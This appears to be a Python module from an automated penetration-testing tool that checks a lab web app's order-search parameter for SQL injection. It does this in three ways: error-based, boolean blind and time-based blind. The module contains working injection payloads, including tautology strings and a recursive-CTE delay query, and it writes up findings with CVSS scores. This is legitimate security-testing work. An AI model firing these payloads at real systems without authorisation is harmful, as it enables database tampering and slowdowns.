"""
M02-02 (part) — SQL injection, verified THREE ways (M04-02):

  * ERROR-BASED: inject a lone quote; if the DB error signature surfaces, the input
    reaches a SQL parser unsafely.
  * BOOLEAN-BASED (blind): send a TRUE condition and a FALSE condition built with the
    same base term. If the two responses differ while a benign control pair does NOT, the
    parameter is injectable. (Statistical, deterministic — not a guess.)
  * TIME-BASED (blind): inject a subquery whose cost we control (a recursive CTE), so the
    SAME parameter measurably delays the response versus a benign baseline. The delay is a
    REAL effect of the injected SQL actually executing — proven with verify.time_inference,
    with clean separation required so page jitter can't cause a false positive.

Target: /orders/search?q=  (string-concatenated LIKE query in the lab app).
"""

from __future__ import annotations

from urllib.parse import urlencode

from ..agent.context_inspector import looks_like_sql_error
from ..verify.blind_sqli import boolean_inference, time_inference
from ..verify.results import Candidate, Evidence, VerificationResult
from .base import AttackContext, AttackModule, token

_PATH = "/orders/search"
_PARAM = "q"
_BASE_TERM = "coffee"

# Time-based tuning. The recursive CTE below does ~N iterations of pure work, so the delay
# scales with N and with the host; 4e6 was ~1.1s over loopback here. The verifier still
# requires CLEAN SEPARATION (slowest baseline < fastest delayed) so this cannot false-positive.
_TIME_CTE_ITERS = 4_000_000
_TIME_SAMPLES = 3
_TIME_MIN_GAP_MS = 400.0


class SqliModule(AttackModule):
    name = "web_sqli"
    vectors = ("sqli",)

    def _url(self, ctx, value):
        return f"{ctx.base_url.rstrip('/')}{_PATH}?{urlencode({_PARAM: value})}"

    def run(self, ctx: AttackContext) -> list[Candidate]:
        evidence: list[Evidence] = []
        methods: list[str] = []

        # --- error-based ---
        err_url = self._url(ctx, "'")
        r_err = ctx.transport.get(err_url, stage="exploitation")
        is_err, sig = looks_like_sql_error(r_err.text)
        if is_err:
            methods.append("error-based SQL injection (database error signature surfaced)")
            evidence.append(Evidence(
                request=f"GET {err_url}",
                observation=f"DB error surfaced: {sig!r} (status {r_err.status})",
                response_excerpt=r_err.text[:200],
            ))

        # --- boolean-based blind ---
        true_payload = f"{_BASE_TERM}%' AND '1'='1' -- "
        false_payload = f"{_BASE_TERM}%' AND '1'='2' -- "
        url_true = self._url(ctx, true_payload)
        url_false = self._url(ctx, false_payload)
        inj_true = ctx.transport.get(url_true, stage="exploitation")
        inj_false = ctx.transport.get(url_false, stage="exploitation")
        # control: two benign, semantically-equivalent searches (LIKE is case-insensitive),
        # so a NON-injectable param returns identical output -> stable baseline.
        ctl_true = ctx.transport.get(self._url(ctx, _BASE_TERM), stage="exploitation")
        ctl_false = ctx.transport.get(self._url(ctx, _BASE_TERM.upper()), stage="exploitation")
        proven_bool, detail = boolean_inference(inj_true, inj_false, ctl_true, ctl_false)
        if proven_bool:
            methods.append("boolean-based blind SQL injection (statistical response difference)")
            evidence.append(Evidence(
                request=f"GET {url_true}  vs  GET {url_false}",
                observation=detail,
                response_excerpt=f"TRUE len={len(inj_true.text)} vs FALSE len={len(inj_false.text)}",
            ))

        # --- time-based blind ---
        # Baseline: benign, unique-per-request terms (unique so the loop governor does not
        # dedupe them). Delayed: the same parameter carrying a recursive-CTE subquery that
        # really executes, so the response is reliably slower.
        base_samples: list[float] = []
        for _ in range(_TIME_SAMPLES):
            r = ctx.transport.get(self._url(ctx, f"{_BASE_TERM}{token('t')}"),
                                  stage="exploitation")
            if not r.blocked:
                base_samples.append(r.elapsed_ms)
        delayed_samples: list[float] = []
        heavy_tpl = (
            f"{_BASE_TERM}%' AND 1=(WITH RECURSIVE c(x) AS "
            f"(SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<{_TIME_CTE_ITERS}) "
            f"SELECT count(*) FROM c) -- "
        )
        for _ in range(_TIME_SAMPLES):
            # a unique trailing comment keeps each request distinct for the governor while
            # the executed work (the CTE) is identical.
            heavy = heavy_tpl + token("n")
            r = ctx.transport.get(self._url(ctx, heavy), stage="exploitation")
            if not r.blocked:
                delayed_samples.append(r.elapsed_ms)
        proven_time, time_detail = time_inference(
            base_samples, delayed_samples, min_delay_ms=_TIME_MIN_GAP_MS)
        if proven_time:
            methods.append("time-based blind SQL injection (injected recursive-CTE delay)")
            evidence.append(Evidence(
                request=f"GET {self._url(ctx, heavy_tpl + '<nonce>')}",
                observation=time_detail,
                response_excerpt=f"baseline={[round(x) for x in base_samples]}ms "
                                 f"delayed={[round(x) for x in delayed_samples]}ms",
            ))

        if not methods:
            ctx.memory.note("SQLi: no injection proven on /orders/search")
            return []

        ctx.memory.note(f"SQLi proven on {_PATH} via {', '.join(methods)}")
        vr = VerificationResult(
            proven=True,
            method=" + ".join(methods),
            evidence=evidence,
            detail="input reaches the SQL layer unsafely",
        )
        return [Candidate(
            vector="sqli",
            asset_id=ctx.asset.asset_id,
            title=f"SQL injection in {_PATH} via '{_PARAM}'",
            description=(
                f"The '{_PARAM}' parameter is concatenated into a SQL LIKE clause without "
                f"parameterisation on {ctx.asset.hostname}, allowing an attacker to alter the "
                f"query. Proven by: {', '.join(methods)}."
            ),
            cwe="CWE-89",
            stride="tampering",
            mitre_attack_id="T1190",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
            cvss_score=9.8,
            severity="critical",
            poc=(
                f"Error-based: GET {err_url}\n"
                f"Boolean TRUE:  GET {url_true}\n"
                f"Boolean FALSE: GET {url_false}"
            ),
            verification=vr,
        )]
